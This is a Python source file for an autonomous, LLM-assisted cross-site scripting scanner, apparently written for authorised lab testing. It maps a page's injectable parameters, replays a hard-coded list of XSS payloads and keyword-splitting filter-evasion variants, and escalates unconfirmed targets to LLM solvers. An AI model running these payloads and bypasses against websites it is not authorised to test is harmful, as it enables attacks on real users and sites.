#!/usr/bin/env python3
"""
xss_coordinator.py — autonomous XSS assessment, XBOW architecture.

Phases (mirrors idor/coordinator.py):
  1. DISCOVERY   enumerate injectable surface: URL params + form inputs
  2. OBJECTIVES  one narrow objective per injection point
  3. SOLVE       fresh LLM solver per objective, bounded iterations;
                 deterministic tools do the lifting, independent
                 zero-LLM validator gates every claim
  4. REPORT      only validator-confirmed findings

Usage:
  python3 xss_coordinator.py --url 'http://lab:5050/search?q=x' \
      --llm-url http://10.40.14.68:30400/v1 --llm-model deepseek-v4.1-flash
"""

import argparse
import json
import re
import sys
import os
import time
import urllib.parse
import urllib.request
import subprocess
import glob
from concurrent.futures import ThreadPoolExecutor, as_completed

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(_HERE, "..", "broken_access_control", "idor"))
from llm_client import LLMClient  # noqa: E402
from xss_solver import XssSolver  # noqa: E402


def discover_surface(url: str, timeout: int = 15) -> dict:
    """Deterministic surface map: URL params + form input fields."""
    req = urllib.request.Request(url, headers={"User-Agent": "xss-coord/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode("utf-8", errors="replace")
    except Exception as e:
        return {"url_params": [], "form_fields": [], "error": str(e)}

    parts = urllib.parse.urlsplit(url)
    url_params = [k for k, _ in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)]
    fields = set()
    for form in re.findall(r"<form[^>]*>(.*?)</form>", body, re.S | re.I):
        for m in re.finditer(r'<(?:input|textarea|select)[^>]*name=["\']?([^"\'>\s]+)', form, re.I):
            fields.add(m.group(1))
    return {"url_params": url_params, "form_fields": sorted(fields)}


def build_objectives(url: str, surface: dict) -> list[dict]:
    params = surface["url_params"] or surface["form_fields"][:4]
    return [{"kind": "xss", "url": url, "param": p} for p in params]


import xss_validator  # noqa: E402

# Canonical context-covering candidates for the deterministic pre-pass.
# Cheap: each is one validator replay, zero LLM tokens.
DET_PASS_PAYLOADS = [
    "<svg onload=alert(1)>",
    "<img src=x onerror=alert(1)>",
    '" autofocus onfocus=alert(1) x="',
    "';alert(1);//",
    "</script><svg onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
]
# Keyword-strip evasion: mechanically insert /**/ (a JS comment the engine
# ignores but that breaks naive keyword filters) into executable keywords.
def mutate_comment_insertion(payloads):
    out = []
    for p in payloads:
        for kw in ("alert", "script", "onerror", "onload"):
            if kw in p:
                mid = len(kw) // 2
                out.append(p.replace(kw, kw[:mid] + "/**/" + kw[mid:]))
                out.append(p.replace(kw, kw + "/**/"))
    return out

DET_PASS_PAYLOADS = DET_PASS_PAYLOADS + mutate_comment_insertion(DET_PASS_PAYLOADS)
# JS-string breakout via arithmetic operators — no semicolons/comments needed:
# '*EXPR*' closes the string, evaluates EXPR, reopens. Also covers the
# keyword-split variant al/**/ert for naive keyword-stripping filters.
DET_PASS_PAYLOADS += [
    "'*alert(1)*'",
    "'+alert(1)+'",
    "'*al/**/ert(1)*'",
    "'+al/**/ert(1)+'",
    "'-al/**/ert(1)-'",
    '"*al/**/ert(1)*"',
    '"+al/**/ert(1)+"',
]


def deterministic_pass(obj: dict) -> dict:
    """Zero-LLM pre-pass: probe reflection, then replay canonical payloads
    through the independent validator. Returns confirmed evidence or the
    reflection knowledge that seeds the LLM escalation."""
    import secrets
    param, url = obj["param"], obj["url"]
    marker = f"detp{secrets.token_hex(3)}<>\"'"
    probe = xss_validator._inject(url, param, marker)
    knowledge = {"param": param, "reflected": False, "context": ""}
    try:
        status, body = xss_validator._fetch(probe)
        idx = body.find(marker)
        if idx != -1:
            knowledge["reflected"] = True
            knowledge["context"] = body[max(0, idx - 100): idx].strip()[-100:]
    except Exception as e:
        knowledge["error"] = str(e)
        return {"confirmed": None, "knowledge": knowledge}

    if not knowledge["reflected"]:
        return {"confirmed": None, "knowledge": knowledge}

    attempts = []
    for payload in DET_PASS_PAYLOADS:
        ev = {"url": url, "param": param, "payload": payload}
        verdict = xss_validator.validate_xss(ev)
        attempts.append({"payload": payload, "outcome": verdict["verdict"],
                         "detail": verdict["reason"]})
        knowledge["attempts"] = attempts
        if verdict["verdict"] == "confirmed":
            return {"confirmed": {**ev, "proof_level": verdict["level"] + " (det-pass)",
                                  "reason": verdict["reason"], "poc": verdict.get("poc_url")},
                    "knowledge": knowledge}
    knowledge["note"] = "reflected verbatim but canonical payloads neutralized — filter active"
    return {"confirmed": None, "knowledge": knowledge}


def engine_pass(url: str, param: str) -> dict:
    """Deep deterministic pass: run the PROVEN engine chain
    (send_payloads -> check_reflection -> recommend_payload --verify --loop).
    This is the same oracle-guided mutation loop that VVM uses — closed
    feedback that learns filter transforms and re-composes bypasses.
    Returns confirmed evidence or engine knowledge for LLM escalation."""
    xss_dir = os.path.dirname(os.path.abspath(__file__))
    skills_dir = os.path.dirname(xss_dir)
    log_dir = os.path.join(os.path.dirname(skills_dir), "log")
    marker = time.time()

    for cmd in ([sys.executable, "send_payloads.py", "--url", url],
                [sys.executable, "check_reflection.py"]):
        r = subprocess.run(cmd, cwd=xss_dir, capture_output=True, text=True, timeout=240)
        if r.returncode != 0:
            err = (r.stdout + r.stderr)[-400:]
            print(f"   ⚠ engine step failed ({os.path.basename(cmd[1])}): {err[-200:]}")
            return {"confirmed": None, "knowledge": {"engine_error": err}}

    # --verify needs a literal {xss_testing} placeholder as the OBJECTIVE
    # param's value — never a guessed param name: injecting into a param the
    # page does not reflect produces a false "inconclusive" for bare URLs.
    parts = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    if any(k == param for k, _ in pairs):
        pairs = [(k, "{xss_testing}" if k == param else v) for k, v in pairs]
    else:
        pairs.append((param, "{xss_testing}"))
    enc = urllib.parse.urlencode(pairs).replace(
        urllib.parse.quote("{xss_testing}", safe=""), "{xss_testing}")
    verify_url = urllib.parse.urlunsplit(
        (parts.scheme, parts.netloc, parts.path, enc, parts.fragment))
    r = subprocess.run(
        [sys.executable, "recommend_payload.py", "--url", verify_url,
         "--verify", "--loop"],
        cwd=xss_dir, capture_output=True, text=True, timeout=300)

    reports = [f for f in glob.glob(os.path.join(log_dir, "*xss_recommendation.json"))
               if os.path.getmtime(f) >= marker - 2]
    if not reports:
        reports = sorted(glob.glob(os.path.join(log_dir, "*xss_recommendation.json")),
                         key=os.path.getmtime)
    if not reports:
        return {"confirmed": None,
                "knowledge": {"engine_error": (r.stdout + r.stderr)[-400:]}}

    rep = json.load(open(max(reports, key=os.path.getmtime)))
    attempts, verified = [], []
    for refl in rep.get("reflections", []):
        for v in refl.get("verification", []):
            ok = v.get("confidence") == "V"
            attempts.append({"payload": v.get("payload", ""),
                             "outcome": "confirmed" if ok else "rejected",
                             "detail": v.get("evidence", "")})
            if ok:
                verified.append(v)
    knowledge = {"engine": "recommend_payload --verify --loop", "attempts": attempts}
    if verified:
        v = verified[0]
        poc = verify_url.replace("{xss_testing}",
                                 urllib.parse.quote(v["payload"], safe=""))
        return {"confirmed": {"url": url, "param": param, "payload": v["payload"],
                              "proof_level": "R/V verified (deterministic engine)",
                              "reason": v.get("evidence", ""), "poc": poc},
                "knowledge": knowledge}
    knowledge["note"] = "engine exhausted without a [V] verdict"
    return {"confirmed": None, "knowledge": knowledge}


def solve_objective(obj: dict, llm: LLMClient, base_host: str) -> dict:
    solver = XssSolver(obj, llm, obj["url"], allow_hosts={base_host})
    res = solver.run()
    return {
        "objective": f"{obj['url']} [param={obj['param']}]",
        "kind": obj["kind"],
        "status": res.status,
        "iterations": res.iterations,
        "evidence": res.evidence,
        "solver": "llm",
        "attempts": res.attempts,
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="Page URL (with or without query params)")
    ap.add_argument("--llm-url", default="http://localhost:11434/v1")
    ap.add_argument("--llm-model", default="qwen3:8b")
    ap.add_argument("--max-objectives", type=int, default=4)
    ap.add_argument("--out", default="xss_coordinator_report.json")
    args = ap.parse_args()

    base_host = urllib.parse.urlsplit(args.url).hostname
    llm = LLMClient(args.llm_url, args.llm_model)
    print("=" * 72)
    print("XSS COORDINATOR — autonomous assessment")
    print(f"url={args.url}  model={args.llm_model}")
    print("=" * 72)

    llm_up = llm.available()
    if not llm_up:
        print("!! LLM backend unreachable — deterministic pass only, no escalation")

    print("\n[1/4] DISCOVERY — mapping injectable surface ...")
    surface = discover_surface(args.url)
    print(f"      url_params={surface['url_params']}  form_fields={surface['form_fields']}")

    objectives = build_objectives(args.url, surface)[: args.max_objectives]
    print(f"\n[2/4] OBJECTIVES — {len(objectives)} injection point(s)")
    for o in objectives:
        print(f"       {o['kind']}  param={o['param']}")

    if not objectives:
        print("\n      no injectable surface found — nothing to solve")
        json.dump({"target": args.url, "solvers": [], "confirmed_findings": []},
                  open(args.out, "w"), indent=2)
        sys.exit(0)

    print("\n[3/4] SOLVE — deterministic pre-pass first, LLM only on exhaustion ...")
    t0 = time.time()
    results = []
    need_llm = []
    for o in objectives:
        det = deterministic_pass(o)
        label = f"{o['url']} [param={o['param']}]"
        if det["confirmed"]:
            results.append({"objective": label, "kind": o["kind"], "status": "confirmed",
                            "iterations": 0, "evidence": det["confirmed"], "solver": "deterministic",
                            "attempts": det["knowledge"].get("attempts", [])})
            print(f"🚨 {label}  → confirmed (deterministic, 0 LLM tokens)")
        else:
            eng = engine_pass(o["url"], o["param"])
            det_attempts = det["knowledge"].get("attempts", [])
            det["knowledge"].update(eng.get("knowledge", {}))
            det["knowledge"]["attempts"] = det_attempts + \
                eng.get("knowledge", {}).get("attempts", [])
            if eng["confirmed"]:
                results.append({"objective": label, "kind": o["kind"], "status": "confirmed",
                                "iterations": 0, "evidence": eng["confirmed"],
                                "solver": "engine",
                                "attempts": det["knowledge"]["attempts"]})
                print(f"🚨 {label}  → confirmed (deterministic engine, 0 LLM tokens)")
            else:
                o["seed_knowledge"] = json.dumps(det["knowledge"])
                need_llm.append(o)
                print(f"   {label}  → engine inconclusive — escalating to LLM")

    if need_llm and llm_up:
        with ThreadPoolExecutor(max_workers=min(4, len(need_llm))) as pool:
            futs = {pool.submit(solve_objective, o, llm, base_host): o for o in need_llm}
            for fut in as_completed(futs):
                r = fut.result()
                results.append(r)
                mark = "🚨" if r["status"] == "confirmed" else "  "
                print(f"{mark} {r['objective']}  → {r['status']} ({r['iterations']} iter, llm)")

    print("\n      —— attempts (VVM-style) ——")
    for r in results:
        for a in (r.get("attempts") or [])[:12]:
            tag = "[V]" if a.get("outcome") in ("confirmed", "verbatim") else "[R]"
            detail = a.get("detail") or a.get("outcome", "")
            print(f"      {tag} {a.get('payload','')[:70]}  — {detail[:70]}")

    confirmed = [r["evidence"] for r in results if r["status"] == "confirmed" and r["evidence"]]
    report = {
        "target": args.url,
        "elapsed_s": round(time.time() - t0, 1),
        "solvers": [{k: v for k, v in r.items() if k != "evidence"} for r in results],
        "confirmed_findings": confirmed,
    }
    with open(args.out, "w") as f:
        json.dump(report, f, indent=2)

    print(f"\n[4/4] REPORT — {round(time.time() - t0, 1)}s elapsed")
    if confirmed:
        print(f"🚨 {len(confirmed)} VALIDATOR-CONFIRMED finding(s):")
        for c in confirmed:
            print(f"   [{c['proof_level']}] {c['param']} :: {c['reason']}")
    else:
        print("no validator-confirmed findings")
    print(f"report → {args.out}")


if __name__ == "__main__":
    main()
